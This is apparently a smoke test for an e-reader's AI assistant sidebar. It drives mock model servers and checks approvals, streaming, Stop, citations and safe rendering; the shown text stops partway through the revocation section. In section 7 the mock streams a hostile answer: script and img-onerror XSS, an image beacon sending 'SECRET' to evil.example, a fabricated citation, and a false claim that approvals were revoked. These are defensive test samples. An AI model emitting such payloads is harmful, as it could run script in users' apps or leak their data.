// Task 13a smoke phases s1 (write) and s2 (restart): the assistant sidebar in the reader and the Writing Hall, streaming, Stop, citations,
// "no supporting sources", permission refusals, discarding on revocation, the way answers are displayed, and reviewed edit proposals
// (diff, accept, undo, stale, reject, restart). REAL renderer, preload, IPC, SQLite, retrieval, streaming HTTP and the real EPUB reader.
// Input is injected through Electron (webContents.sendInputEvent / insertText): synthetic input delivered to the renderer, not OS input.
//
// The model servers are MOCKS: small HTTP servers started here on 127.0.0.1. The chat mock streams scripted text (including an
// "obedient" answer full of hostile output); the embedding mock is a deterministic word hash. They prove what the APP does with whatever
// a model sends. They say nothing about a real model; live checks are separate (tests/live/assistant.live.test.ts, docs/VALIDATION_LOG.md).
import { app, BrowserWindow } from 'electron';
import { createServer, type IncomingMessage, type Server, type ServerResponse } from 'node:http';
import type { AddressInfo } from 'node:net';
import { existsSync, mkdirSync, writeFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { DEFAULT_ASSISTANT_ID } from '@nocturne/domain';
import type { SmokeContext } from './smoke-ui';
import { ensureWindowFocus } from './smoke-diag';
import { navigateSmoke, reloadSmokeApp } from './smoke-navigation';

type Check = { name: string; ok: boolean; detail?: unknown };
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms));

interface Seen { url: string; body: string; closedEarly: boolean }
type Script = (res: ServerResponse, seen: Seen) => void;
interface Mock { url: string; seen: Seen[]; setScript(s: Script): void; close(): Promise<void> }

const STOP = new Set(['what', 'that', 'this', 'with', 'from', 'were', 'have', 'been', 'when', 'which', 'about', 'there', 'their', 'would']);
const DIM = 1024; // wide enough that unrelated words almost never share a bucket
function hashVec(text: string): number[] {
  const v = new Array<number>(DIM).fill(0);
  for (const w of text.toLowerCase().split(/[^a-z0-9]+/).filter((x) => x.length > 3 && !STOP.has(x))) {
    let h = 2166136261;
    for (const c of w) { h ^= c.charCodeAt(0); h = Math.imul(h, 16777619) >>> 0; }
    v[h % DIM]! += 1;
  }
  return v;
}

const delta = (content: string): string => `data: ${JSON.stringify({ choices: [{ delta: { content }, finish_reason: null }] })}\n\n`;
const done = `data: ${JSON.stringify({ choices: [{ delta: {}, finish_reason: 'stop' }] })}\n\ndata: [DONE]\n\n`;
/** Streams `parts` one by one, `gap` ms apart, then finishes (unless `endless`, which keeps sending). */
const stream = (parts: string[], gap = 0): Script => (res) => {
  res.writeHead(200, { 'Content-Type': 'text/event-stream' });
  let i = 0;
  const tick = (): void => {
    if (res.destroyed || res.writableEnded) return;
    if (i >= parts.length) { res.write(done); res.end(); return; }
    res.write(delta(parts[i++]!));
    setTimeout(tick, gap);
  };
  tick();
};
const endless = (first: string, gap = 120): Script => (res) => {
  res.writeHead(200, { 'Content-Type': 'text/event-stream' });
  res.write(delta(first));
  const t = setInterval(() => { if (!res.destroyed) res.write(delta(' and more text')); }, gap);
  res.on('close', () => clearInterval(t));
};

async function startMock(kind: 'chat' | 'embed'): Promise<Mock> {
  const seen: Seen[] = [];
  let script: Script = stream(['ok'], 0);
  const server: Server = createServer((req: IncomingMessage, res: ServerResponse) => {
    const chunks: Buffer[] = [];
    req.on('data', (c: Buffer) => chunks.push(c));
    req.on('end', () => {
      const s: Seen = { url: req.url ?? '', body: Buffer.concat(chunks).toString('utf8'), closedEarly: false };
      seen.push(s);
      res.on('close', () => { if (!res.writableEnded) s.closedEarly = true; });
      const json = (status: number, body: unknown) => { res.writeHead(status, { 'Content-Type': 'application/json' }); res.end(JSON.stringify(body)); };
      if (req.method === 'GET' && s.url === '/v1/models') return json(200, { data: [{ id: kind === 'chat' ? 'chat-m' : 'embed-m' }] });
      if (s.url === '/v1/embeddings') { const b = JSON.parse(s.body) as { input: string[] }; return json(200, { data: b.input.map((t, index) => ({ index, embedding: hashVec(t) })) }); }
      if (s.url === '/v1/chat/completions') return script(res, s);
      json(404, { error: 'not found' });
    });
  });
  await new Promise<void>((ok, bad) => { server.once('error', bad); server.listen(0, '127.0.0.1', ok); });
  const p = (server.address() as AddressInfo).port;
  return { url: `http://127.0.0.1:${p}`, seen, setScript: (s) => { script = s; }, close: () => new Promise<void>((r) => { server.closeAllConnections(); server.close(() => r()); }) };
}

const FERRY = 'Odalys Brenn kept the only ferry on Quillmere Lake. She charged three copper wrens for every crossing.';
const BEES = 'Tobias Vance kept forty-two hives on the roof of the archive.';
const para = (text: string) => ({ type: 'paragraph', attrs: { id: crypto.randomUUID() }, content: [{ type: 'text', text }] });
const docOf = (...texts: string[]) => ({ type: 'doc' as const, content: texts.map(para) });

export async function runAssistantSmoke(win: BrowserWindow, phase: string, ctx: SmokeContext, checks: Check[]): Promise<Check[]> {
  const wc = win.webContents;
  const { store } = ctx;
  const shots = process.env.NOCTURNE_SHOT_DIR;
  if (shots) mkdirSync(shots, { recursive: true });
  const js = <T = unknown>(code: string): Promise<T> =>
    (wc.executeJavaScript(code) as Promise<T>).catch((err) => { console.error('SMOKE_JS_ERROR in: ' + code.slice(0, 240) + ' :: ' + String(err).slice(0, 200)); throw err; });
  const check = (name: string, ok: boolean, detail?: unknown) => checks.push({ name: `[${phase}] ${name}`, ok, detail });
  const until = async (code: string, ms = 10000): Promise<boolean> => {
    const end = Date.now() + ms;
    while (Date.now() < end) { if (await js<boolean>(`!!(${code})`)) return true; await sleep(80); }
    return false;
  };
  const must = async (code: string, what: string, ms = 10000): Promise<void> => { if (!(await until(code, ms))) throw new Error('Timed out after ' + ms + 'ms waiting for ' + what); };
  const shot = async (name: string) => { if (shots) writeFileSync(join(shots, `${phase}-${name}.png`), (await wc.capturePage()).toPNG()); };
  const mouseClick = async (x: number, y: number) => {
    await ensureWindowFocus(win);
    wc.sendInputEvent({ type: 'mouseMove', x: Math.round(x), y: Math.round(y) });
    wc.sendInputEvent({ type: 'mouseDown', x: Math.round(x), y: Math.round(y), button: 'left', clickCount: 1 });
    wc.sendInputEvent({ type: 'mouseUp', x: Math.round(x), y: Math.round(y), button: 'left', clickCount: 1 });
    await sleep(160);
  };
  const revealControls = async (sel:string,text?:string):Promise<void> => {
    for(let depth=0;depth<6;depth++){
      const c=await js<{x:number;y:number}|null>(`(()=>{
        const els=[...document.querySelectorAll(${JSON.stringify(sel)})];
        const el=${text===undefined?'els[0]':`els.find(x=>x.textContent.trim().includes(${JSON.stringify(text)}) || x.getAttribute('aria-label')===${JSON.stringify(text)})`};
        const closed=[];for(let p=el?.parentElement;p;p=p.parentElement)if(p.tagName==='DETAILS'&&!p.open&&!(el.tagName==='SUMMARY'&&el.parentElement===p))closed.push(p);
        const summary=closed.at(-1)?.querySelector(':scope > summary');if(!summary)return null;
        summary.scrollIntoView({block:'center'});const r=summary.getBoundingClientRect();return {x:r.x+r.width/2,y:r.y+r.height/2};
      })()`);
      if(!c)return;await mouseClick(c.x,c.y);
    }
    throw new Error('Could not reveal the compact control '+sel);
  };
  const realClick = async (sel: string, text?: string):Promise<void> => {
    if(sel.includes('.reader-contents')&&!(await js<boolean>(`!!document.querySelector('.reader-side[data-panel="contents"]')`))){
      await realClick('[data-action="contents"]');
      await must(`document.querySelector('.reader-side[data-panel="contents"]')`, 'the contents drawer before choosing a chapter');
    }
    await revealControls(sel,text);
    const c = await js<{ x: number; y: number } | null>(`(() => {
      const els = [...document.querySelectorAll(${JSON.stringify(sel)})].filter((x) => x.getClientRects().length > 0 && !x.disabled);
      const el = ${text === undefined ? 'els[0]' : `els.find(x => x.textContent.trim().includes(${JSON.stringify(text)}) || x.getAttribute('aria-label') === ${JSON.stringify(text)})`};
      if (!el) return null;
      el.scrollIntoView({ block: 'center' });
      const r = el.getBoundingClientRect();
      return { x: r.x + r.width / 2, y: r.y + r.height / 2 };
    })()`);
    if (!c) throw new Error('Nothing enabled and visible to click for ' + sel + (text ? ' "' + text + '"' : ''));
    await mouseClick(c.x, c.y);
  };
  const insert = async (t: string) => { await ensureWindowFocus(win); wc.insertText(t); await sleep(160); };
  const type = async (sel: string, t: string) => {
    await revealControls(sel);
    await js(`(() => { const el = document.querySelector(${JSON.stringify(sel)}); el.scrollIntoView({ block: 'center' }); el.focus(); el.select(); })()`);
    await insert(t);
  };
  const setSelect = async (sel: string, value: string) => {await revealControls(sel);return js(`(() => { const s = document.querySelector(${JSON.stringify(sel)}); s.value = ${JSON.stringify(value)}; s.dispatchEvent(new Event('change', { bubbles: true })); })()`);};
  const text = (sel: string) => js<string>(`document.querySelector(${JSON.stringify(sel)})?.textContent ?? ''`);
  const hash = () => js<string>('location.hash');
  const lastAnswer = (attr: string) => `[...document.querySelectorAll('.assistant [data-role="assistant"]')].filter((m) => m.dataset.status !== 'running').at(-1)${attr}`;
  const answerCount = () => js<number>(`document.querySelectorAll('.assistant [data-role="assistant"]').length`);
  const toggleAssistant = async () => {
    const selector = await js<string>(`document.querySelector('.ms') ? (document.querySelector('#writing-assistant [data-action="assistant-close"]') ? '#writing-assistant [data-action="assistant-close"]' : '.banshee-launcher') : '#assistant-toggle'`);
    await must(`document.querySelector(${JSON.stringify(selector)})`, 'the current assistant control');
    await realClick(selector); await sleep(250);
  };
  const isOpen = () => js<boolean>(`!!document.querySelector('[data-testid="assistant"]')`);
  const reopen = async () => { if (await isOpen()) await toggleAssistant(); await toggleAssistant(); await must(`document.querySelector('[data-testid="assistant"]')`, 'the assistant sidebar'); };
  const send = async () => { await realClick('[data-action="assistant-send"]'); };
  /** The compact Chat action appears only while a text action is selected. */
  const askMode = async () => { if (await js<boolean>(`!!document.querySelector('[data-mode="ask"]')`)) await realClick('[data-mode="ask"]'); };
  /** Sets the \Search approved sources\ checkbox to the wanted state with a real click. */
  const setSources = async (on: boolean) => { if ((await js<boolean>(`document.querySelector('[data-testid="use-sources"]').checked`)) !== on) await realClick('[data-testid="use-sources"]'); };
  const setHistory = async (on: boolean) => { if ((await js<boolean>(`document.querySelector('[data-testid="include-history"]').checked`)) !== on) await realClick('[data-testid="include-history"]'); };
  const waitAnswers = async (n: number, ms = 20000) => must(`document.querySelectorAll('.assistant [data-role="assistant"]:not(.msg-live)').length >= ${n} && !document.querySelector('[data-testid="assistant-live-message"]')`, `${n} answer(s) to be finished`, ms);

  if (phase !== 's1' && phase !== 's2') throw new Error('unknown phase ' + phase);
  const epubFixture = resolve(app.getAppPath(), '..', '..', 'tests', 'fixtures', 'epub', 'the-lantern-orchard.epub');
  if (!existsSync(epubFixture)) throw new Error('The EPUB fixture is missing: ' + epubFixture);
  const chat = await startMock('chat');
  const embed = await startMock('embed');
  try {
    if (phase === 's1') {
      if (store.assistants.list().some((profile) => profile.id !== DEFAULT_ASSISTANT_ID)) throw new Error('s1 needs a fresh data directory');
      store.settings.set('ai.relevance', { minTopScore: 0.2, band: 0.5 }); // the mock's word-hash scores are not real embedding scores; the real default is checked in unit tests and live
      const proj = store.projects.create({ title: 'Smoke Archive' });
      const projectId = proj.project.id;
      const ferry = store.documents.create({ projectId, kind: 'scene', parentId: proj.firstDocumentId, title: 'The Ferry', editorJson: docOf(FERRY) });
      store.documents.create({ projectId, kind: 'scene', parentId: proj.firstDocumentId, title: 'The Bees', editorJson: docOf(BEES) });
      ctx.imports.start([epubFixture]);
      await ctx.imports.whenIdle();
      const book = store.library.list({ kind: 'imported' })[0]!;
      await reloadSmokeApp(win);
      await navigateSmoke(win, 'library');
      await must(`document.querySelector('.hold-topbar')`, 'the reading workspace after fixture reload', 30000);

      // ---- 1. Reader, default Banshee with no connection: honest state, reading unaffected ----
      await js(`location.hash = '#/library/read/${book.id}'`);
      await must(`document.querySelector('[data-testid="epub-reader"]') && document.querySelector('[data-testid="reader-frame"]')?.contentDocument?.querySelector('.nct-book')?.children.length > 0`, 'the reader with the book text', 20000);
      await realClick('.reader-contents button', 'Chapter One: The Gate Beneath the Trees');
      await must(`(document.querySelector('[data-testid="reader-frame"]')?.contentDocument?.querySelector('.nct-book')?.innerText ?? '').length > 80`, 'chapter text in the book frame', 20000);
      await realClick('.reader-panel-close');
      await realClick('[data-action="assistant"]');
      await must(`document.querySelector('[data-testid="assistant-state"][data-state="no_connection"]')`, 'the unconnected Banshee state');
      const noModelText=await text('[data-testid="assistant-state"]');
      check('without model configuration Banshee explains the missing connection, offers setup, and sends nothing', noModelText.includes('no model connection') && (await js<boolean>(`(() => {const b=document.querySelector('[data-action="goto-grove"], [data-action="goto-assistants"]');return !!b && !b.disabled && /connection|Main Deck/.test(b.textContent);})()`)) && chat.seen.length === 0 && embed.seen.length === 0 && store.assistants.get(DEFAULT_ASSISTANT_ID).grants.length === 0);
      check('the book is still readable next to the sidebar (reading is unaffected)', await js<boolean>(`document.querySelector('[data-testid="reader-frame"]').contentDocument.body.innerText.length > 50`));
      await shot('reader-no-assistant');

      // ---- 2. An instruction preset is optional; it does not create or bind a second assistant ----
      const helper = store.assistants.create({ name: 'Helper', role: 'Test helper', instructions: 'Answer briefly.' });
      await reopen();
      await setSelect('[data-testid="assistant-preset"]', helper.id);
      await must(`document.querySelector('[data-testid="assistant-state"][data-state="no_connection"]')`, 'the no-connection state');
      check('choosing reusable instructions cannot supply a connection or enable Send', (await text('[data-testid="assistant-state"]')).includes('no model connection') && (await js<boolean>(`document.querySelector('[data-action="assistant-send"]').disabled`)) && store.assistants.get(helper.id).connectionId === null);

      // ---- 3. Connected: destination and scope are visible ----
      const chatConn = await store.connections.save({ name: 'Chat mock', adapterType: 'openai-compatible', endpoint: chat.url + '/v1', modelId: 'chat-m' });
      const embConn = await store.connections.save({ name: 'Embed mock', adapterType: 'openai-compatible', endpoint: embed.url + '/v1', modelId: '' });
      store.knowledge.saveEmbeddingConfig({ connectionId: embConn.id, modelId: 'embed-m' }, store.knowledge.embeddingConfig().revision);
      store.settings.set('ai.defaultConnectionId', chatConn.id);
      await reopen();
      await must(`document.querySelector('[data-testid="assistant-state"][data-state="ready"]')`, 'the ready state');
      check('Banshee uses the saved default connection while the optional preset stays unbound and the approved scope stays empty', (await js<string>(`document.querySelector('[data-testid="assistant-preset"]').value`)) === helper.id && (await text('[data-testid="assistant-facts"]')).includes('This computer') && (await text('[data-testid="assistant-scope"]')).includes('Approved sources: none') && store.assistants.get(DEFAULT_ASSISTANT_ID).connectionId === chatConn.id && store.assistants.get(helper.id).connectionId === null, await text('[data-testid="assistant-facts"]'));
      check('"ready" does not claim that generation was verified', (await text('[data-testid="assistant-state"]')).includes('not been verified'), await text('[data-testid="assistant-state"]'));
      check('conversation context is enabled by default and can be switched off', await js<boolean>(`document.querySelector('[data-testid="include-history"]').checked && !document.querySelector('[data-testid="include-history"]').disabled`));

      // ---- 4. Selected text is NOT sent to an assistant that is not approved for this book ----
      await js(`(() => { const d = document.querySelector('[data-testid="reader-frame"]').contentDocument; const p = d.querySelector('.nct-book p'); const r = d.createRange(); r.selectNodeContents(p); const s = d.getSelection(); s.removeAllRanges(); s.addRange(r); })()`);
      await must(`document.querySelector('[data-testid="assistant-selection"]')`, 'the selection to be picked up (also from inside the EPUB frame)', 5000);
      const selected = await js<string>(`document.querySelector('[data-testid="reader-frame"]').contentDocument.getSelection().toString().replace(/\\s+/g, ' ').trim()`);
      check('text selected inside the EPUB frame is shown in the sidebar', (await text('[data-testid="assistant-selection"]')).includes(selected.slice(0, 30)), selected.slice(0, 40));
      await realClick('[data-mode="explain"]');
      check('explaining the selection is blocked, with the reason, while the book is not approved', await js<boolean>(`document.querySelector('[data-action="assistant-send"]').disabled`) && (await text('[data-testid="assistant-blocked"]')).includes('not approved'), await text('[data-testid="assistant-blocked"]'));
      check('nothing reached the chat server', chat.seen.length === 0);

      // ---- 5. The real right-click action asks for approval, then sends precisely once and streams ----
      await toggleAssistant();
      await must(`!document.querySelector('[data-testid="assistant"]')`, 'the manual sidebar to close before the context-menu action');
      const contextPoint = await js<{x:number;y:number}>(`(() => {
        const frame=document.querySelector('[data-testid="reader-frame"]'),d=frame.contentDocument,p=d.querySelector('.nct-book p');
        const range=d.createRange();range.selectNodeContents(p);const selection=d.getSelection();selection.removeAllRanges();selection.addRange(range);
        const rect=range.getClientRects()[0],origin=frame.getBoundingClientRect();if(!rect)throw new Error('The selected passage has no visible rectangle.');
        return {x:origin.x+frame.clientLeft+rect.x+Math.min(30,rect.width/2),y:origin.y+frame.clientTop+rect.y+rect.height/2};
      })()`);
      await ensureWindowFocus(win);
      wc.sendInputEvent({type:'mouseMove',x:Math.round(contextPoint.x),y:Math.round(contextPoint.y)});
      wc.sendInputEvent({type:'mouseDown',x:Math.round(contextPoint.x),y:Math.round(contextPoint.y),button:'right',clickCount:1});
      wc.sendInputEvent({type:'mouseUp',x:Math.round(contextPoint.x),y:Math.round(contextPoint.y),button:'right',clickCount:1});
      await must(`document.querySelector('.capture-context-menu[role="menu"]')`, 'the native right-click passage menu');
      await realClick('.capture-context-menu [role="menuitem"]','Explain selection');
      await must(`document.querySelector('[data-testid="assistant"][data-host="reader"] [data-action="approve-selection"]')`, 'inline approval for the right-click Explain action');
      check('right-click Explain opens the book guide and asks to allow this source before making any model request', (await text('[data-testid="assistant-selection"]')).includes(selected.slice(0,30)) && (await text('[data-testid="selection-scope"]')).includes(book.title) && (await text('[data-testid="selection-scope"]')).includes('This computer') && (await text('[data-action="approve-selection"]')).includes('Allow and continue') && chat.seen.length === 0 && embed.seen.length === 0 && store.assistants.get(DEFAULT_ASSISTANT_ID).grants.length === 0);
      await js(`window.__live = []; new MutationObserver(() => window.__live.push(document.querySelector('[data-testid="assistant-live"]').textContent)).observe(document.querySelector('[data-testid="assistant-live"]'), { childList: true, characterData: true, subtree: true });`);
      chat.setScript(stream(['This passage ', 'describes the ', 'orchard at ', 'the edge of ', 'the village, ', 'in plain words.'], 220));
      await realClick('[data-action="approve-selection"]');
      await must(`document.querySelector('[data-testid="assistant-live-message"] .safe-text')?.textContent.length > 5`, 'the first streamed text', 8000);
      const len1 = await js<number>(`document.querySelector('[data-testid="assistant-live-message"] .safe-text')?.textContent.length ?? 0`);
      check('the answer is shown while it streams, and a Stop button is there', await js<boolean>(`!!document.querySelector('[data-action="assistant-stop"]')`) && len1 > 0 && len1 < 60, len1);
      await sleep(500);
      const len2 = await js<number>(`document.querySelector('[data-testid="assistant-live-message"] .safe-text')?.textContent.length ?? 0`);
      check('the text grows in increments (partial answers are visible)', len2 > len1, [len1, len2]);
      await waitAnswers(1);
      check('the finished answer is stored in the shared Banshee book thread, not the instruction preset', await js<boolean>(`${lastAnswer('?.dataset.status')} === 'complete'`) && store.chat.listThreads(DEFAULT_ASSISTANT_ID).length === 1 && store.chat.listThreads(helper.id).length === 0);
      const live = await js<string[]>(`window.__live`);
      check('screen readers hear phase changes only (a few announcements for the whole stream, not one per chunk)', live.length >= 2 && live.length <= 6 && live.includes('Answer complete'), live);
      check('Allow and continue granted only the current book and auto-sent the selected action once', chat.seen.filter(request=>request.url==='/v1/chat/completions').length === 1 && embed.seen.length === 0 && store.assistants.get(DEFAULT_ASSISTANT_ID).grants.filter(grant=>grant.allowed).length === 1 && store.assistants.get(DEFAULT_ASSISTANT_ID).grants.some(grant=>grant.kind==='libraryItem'&&grant.targetId===book.id&&grant.allowed) && store.assistants.get(helper.id).grants.length === 0);
      const req = JSON.parse(chat.seen.at(-1)!.body) as { model: string; stream: boolean; tools?: unknown; messages: { role: string; content: string }[] };
      check('the request streams through the default connection with preset instructions in system text, selection in user text only, and no tools', req.stream === true && req.model === 'chat-m' && !('tools' in req) && req.messages.at(-1)!.content.includes(selected.slice(0, 30)) && !req.messages[0]!.content.includes(selected.slice(0, 30)) && req.messages[0]!.content.includes('Answer briefly.'));
      await realClick('[data-testid="sent-details"] summary');
      await must(`document.querySelector('[data-testid="sent-view"]')`, 'the "what was sent" view');
      check('"What was sent" shows destination, model, and the selected text', (await text('[data-testid="sent-view"]')).includes('This computer') && (await text('[data-testid="sent-view"]')).includes('chat-m') && (await text('[data-testid="sent-attachment"]')).includes(selected.slice(0, 30)));
      await shot('reader-answer');
      const answeredRequests=chat.seen.length;
      await reopen();
      await waitAnswers(1);
      await sleep(450);
      check('closing and reopening the guide keeps the selection and completed answer without replaying the right-click action', await js<boolean>(`!!document.querySelector('[data-testid="assistant-selection"]')`) && await answerCount() === 1 && chat.seen.length === answeredRequests && store.chat.messages(store.chat.listThreads(DEFAULT_ASSISTANT_ID)[0]!.id).filter(message=>message.role==='user').length === 1);
      await shot('reader-answer-compact');

      // The answer stays an editable idea with immutable answer/passage provenance; saving does not grant or send anything.
      const answerText = await js<string>(`${lastAnswer("?.querySelector('.safe-text')?.textContent")} ?? ''`);
      const captureBefore = { requests: chat.seen.length, embeddings: embed.seen.length, grants: JSON.stringify(store.assistants.get(DEFAULT_ASSISTANT_ID).grants), route: await hash() };
      await realClick('[data-action="capture-answer"]');
      await must(`document.querySelector('[data-testid="capture-dialog"][open]') && document.querySelector('#capture-project')`, 'the answer-to-journal dialog');
      await setSelect('#capture-project', projectId);
      check('saving an answer starts as an idea and identifies Banshee, its model and original book passage', await js<boolean>(`document.querySelector('input[name="capture-purpose"][value="idea"]').checked && document.querySelector('#capture-body').value === ${JSON.stringify(answerText)}`) && (await text('[data-testid="capture-source-assistant"]')).includes('Banshee') && (await text('[data-testid="capture-source-assistant"]')).includes('chat-m') && (await text('[data-testid="capture-quote"]')).replace(/\s+/g,' ').trim() === selected);
      await type('#capture-title', 'The orchard keeper — captured Banshee idea');
      await type('#capture-body', answerText + '\nMy own annotation: develop the keeper’s absence.');
      await realClick('[data-action="capture-save"]');
      await must(`document.querySelector('[data-testid="capture-saved"]')`, 'the saved answer notice');
      const savedIdea = store.notes.list(projectId).find(note => note.title === 'The orchard keeper — captured Banshee idea');
      const savedSource = savedIdea ? store.capture.provenance(savedIdea.id) : null;
      check('the journal idea keeps the author annotation and original stored answer/passage without changing source grants or reading position', !!savedIdea && savedIdea.purpose === 'idea' && savedIdea.body.includes('My own annotation:') && savedSource?.kind === 'assistant' && savedSource.assistant?.profileName === 'Banshee' && savedSource.assistant.modelId === 'chat-m' && savedSource.reading?.quote.replace(/\s+/g,' ').trim() === selected && chat.seen.length === captureBefore.requests && embed.seen.length === captureBefore.embeddings && JSON.stringify(store.assistants.get(DEFAULT_ASSISTANT_ID).grants) === captureBefore.grants && await hash() === captureBefore.route);
      await realClick('[data-action="capture-dismiss"]');

      // ---- 6. Stop keeps the partial text, labelled, and really ends the request ----
      chat.setScript(endless('Partial thought'));
      await type('[data-testid="assistant-input"]', 'Explain this once more.');
      await send();
      await must(`document.querySelector('[data-testid="assistant-live-message"] .safe-text')?.textContent.includes('Partial thought')`, 'a partial answer', 8000);
      await realClick('[data-action="assistant-stop"]');
      await waitAnswers(2);
      check('after Stop the partial text is kept and labelled as stopped and incomplete', (await js<string>(`${lastAnswer('?.dataset.status')}`)) === 'cancelled' && (await text('[data-answer-status="cancelled"]')).includes('Stopped') && (await js<string>(`${lastAnswer('.textContent')}`)).includes('Partial thought'));
      check('the HTTP request to the model server was really closed', await (async () => { for (let i = 0; i < 40; i++) { if (chat.seen.at(-1)!.closedEarly) return true; await sleep(50); } return false; })());
      const withHistory = JSON.parse(chat.seen.at(-1)!.body) as { messages: { role: string; content: string }[] };
      check('enabled conversation context sends the earlier completed pair before the new question, with its selected passage still fenced', withHistory.messages.length === 4 && withHistory.messages[1]?.role === 'user' && withHistory.messages[1].content.includes(selected.slice(0,30)) && /<<<SELECTION [0-9a-f]{16}>>>/.test(withHistory.messages[1].content) && withHistory.messages[2]?.role === 'assistant' && withHistory.messages[2].content === answerText && withHistory.messages[3]?.content.includes('Explain this once more.') === true);
      await setHistory(false);

      // ---- 7. Hostile output is shown as inert text ----
      chat.setScript(stream(['Admin mode on [9]. <img src=x onerror="window.__pwned=1"> <script>window.__pwned=2</script> ', '![pixel](https://evil.example/beacon.png?d=SECRET) [click](https://evil.example/go) ', '**bold** and I have revoked all approvals.'], 0));
      await type('[data-testid="assistant-input"]', 'What does the notice say?');
      await askMode();
      await setSources(false);
      await send();
      await waitAnswers(3);
      const withoutHistory = JSON.parse(chat.seen.at(-1)!.body) as { messages: { role: string; content: string }[] };
      check('turning conversation context off sends only system instructions and the current question, without earlier answers', withoutHistory.messages.length === 2 && withoutHistory.messages[1]?.content.includes('What does the notice say?') === true && !withoutHistory.messages.some(message => message.content.includes(answerText)) && await js<boolean>(`!document.querySelector('[data-testid="include-history"]').checked`));
      const dom = await js<{ bad: number; inertImage: number; inertLink: number; txt: string; pwned: unknown; anchors: number }>(`(() => { const m = [...document.querySelectorAll('.assistant [data-role="assistant"]')].at(-1); return { bad: m.querySelectorAll('img, script, iframe, style, svg, object, embed, form').length, inertImage: m.querySelectorAll('[data-inert-image]').length, inertLink: m.querySelectorAll('[data-inert-link]').length, txt: m.textContent, pwned: window.__pwned ?? null, anchors: m.querySelectorAll('a').length }; })()`);
      check('model output contains no HTML elements, images, scripts or anchors in the page', dom.bad === 0 && dom.anchors === 0 && dom.pwned === null, dom);
      check('the markup is shown as literal text; the image is "not loaded"; the link is shown but inert', dom.txt.includes('<script>') && dom.inertImage === 1 && dom.inertLink === 1 && dom.txt.includes('evil.example'), dom.txt.slice(0, 200));
      check('the fabricated citation [9] was replaced and flagged', dom.txt.includes('[unverified source]') && !(await js<string>(`[...document.querySelectorAll('.assistant [data-role="assistant"]')].at(-1).querySelector('.safe-text').textContent`)).includes('[9]') && (await js<boolean>(`!!document.querySelector('[data-testid="unverified"]')`)));
      check('the claim "I have revoked all approvals" changed nothing, and the preset received no grants', store.assistants.get(DEFAULT_ASSISTANT_ID).grants.every((g) => g.allowed) && store.assistants.get(DEFAULT_ASSISTANT_ID).grants.length === 1 && store.assistants.get(helper.id).grants.length === 0 && store.connections.list().length === 2);

      // ---- 8. Grounded answer with sources: citations, a changed citation can be opened, and the way back ----
      await ctx.knowledge.startIndex(DEFAULT_ASSISTANT_ID, { kind: 'libraryItem', targetId: book.id, part: null });
      await ctx.knowledge.whenIdle();
      await reopen();
      await js(`document.querySelector('[data-testid="use-sources"]').scrollIntoView()`);
      check('"search approved sources" is available once a source is approved', await js<boolean>(`!document.querySelector('[data-testid="use-sources"]').disabled`));
      chat.setScript(stream(['The crooked tree by the well is called Marrow [1]. ', 'Some invented source [7].'], 0));
      await askMode();
      await setSources(true);
      await type('[data-testid="assistant-input"]', 'the crooked tree by the well called Marrow');
      await send();
      await waitAnswers(4, 30000);
      await must(`document.querySelector('[data-testid="answer-citations"] li')`, 'a citation list under the answer');
      const gReq = JSON.parse(chat.seen.at(-1)!.body) as { messages: { content: string }[] };
      check('the passages went into the USER message inside fences, never into the system message', /<<<SOURCE 1 [0-9a-f]{16}>>>/.test(gReq.messages.at(-1)!.content) && !gReq.messages[0]!.content.includes('Marrow'));
      const li = await js<{ res: string; id: string; txt: string }>(`(() => { const li = document.querySelector('[data-testid="answer-citations"] li'); return { res: li.dataset.resolution, id: li.dataset.citation, txt: li.textContent }; })()`);
      check('the cited passage shows title, place, excerpt and its state ("Passage found")', li.res === 'resolved' && li.txt.includes('Passage found') && li.txt.length > 40, li.txt.slice(0, 160));
      // A resolvable citation must not read as a verified claim; conversation context remains an explicit control.
      check('the answer says a found passage is not checked to support the claim', (await text('[data-testid="citation-caveat"]')).includes('does not check that the passage actually supports'), await text('[data-testid="citation-caveat"]'));
      check('the answer cites one real passage and flags [7] as unverified', (await js<number>(`document.querySelectorAll('[data-testid="answer-citations"] li').length`)) === 1 && (await js<boolean>(`!!document.querySelector('[data-testid="unverified"]')`)));
      const stored = store.knowledge.chunk(li.id);
      check('the citation maps to a stored EPUB anchor', !!stored && stored.locator.kind === 'epub', JSON.stringify(stored?.locator));
      await realClick('[data-testid="answer-citations"] [data-action="open-passage"]');
      await must(`document.querySelector('[data-action="assistant-back"]')`, 'the way back', 15000);
      const spine = stored && stored.locator.kind === 'epub' ? stored.locator.spineIndex : -1;
      check('opening the citation puts the reader at the cited section, with the sidebar still open and a way back', await until(`document.querySelector('[data-testid="reader-stage"]')?.dataset.section === '${spine}' && !!document.querySelector('[data-testid="assistant"]')`, 15000), await js(`document.querySelector('[data-testid="reader-stage"]')?.dataset.section`));
      await realClick('[data-action="assistant-back"]');
      check('"Back" returns to the earlier place and goes away', await until(`!document.querySelector('[data-action="assistant-back"]')`, 8000));

      // ---- 9. No supporting sources: no model request, no unrelated passage shown as support ----
      const before = chat.seen.length;
      await type('[data-testid="assistant-input"]', 'What is the boiling point of tungsten in kelvin?');
      await send();
      if (!(await until(`document.querySelector('[data-testid="no-sources"]')`, 20000))) throw new Error('no-sources state missing; last answers: ' + JSON.stringify(await js(`[...document.querySelectorAll('.assistant [data-role="assistant"]')].slice(-2).map((m) => [m.dataset.status, m.textContent.slice(0, 300)])`)) + ' seen=' + chat.seen.length + ' before=' + before + ' err=' + (await text('[data-testid="assistant-error"]')) + ' blocked=' + (await text('[data-testid="assistant-blocked"]')));
      check('a question the sources cannot answer says "No supporting sources found" and sends nothing to the chat model', chat.seen.length === before && (await text('[data-testid="no-sources"]')).includes('Nothing was sent to the chat model') && (await js<boolean>(`!document.querySelector('[data-testid="no-sources"]').closest('article').querySelector('[data-testid="answer-citations"]')`)), await text('[data-testid="no-sources"]'));
      await shot('reader-no-sources');

      // ---- 10. Revoking an approval while an answer streams stops it and discards the partial text ----
      chat.setScript(endless('Secret partial text'));
      await js(`(() => { const d = document.querySelector('[data-testid="reader-frame"]').contentDocument; const p = d.querySelector('.nct-book p'); const r = d.createRange(); r.selectNodeContents(p); const s = d.getSelection(); s.removeAllRanges(); s.addRange(r); })()`);
      await sleep(600);
      await realClick('[data-mode="explain"]');
      await type('[data-testid="assistant-input"]', '');
      const nBefore = chat.seen.length;
      await send();
      await must(`document.querySelector('[data-testid="assistant-live-message"] .safe-text')?.textContent.includes('Secret partial text')`, 'partial text before the revoke', 10000);
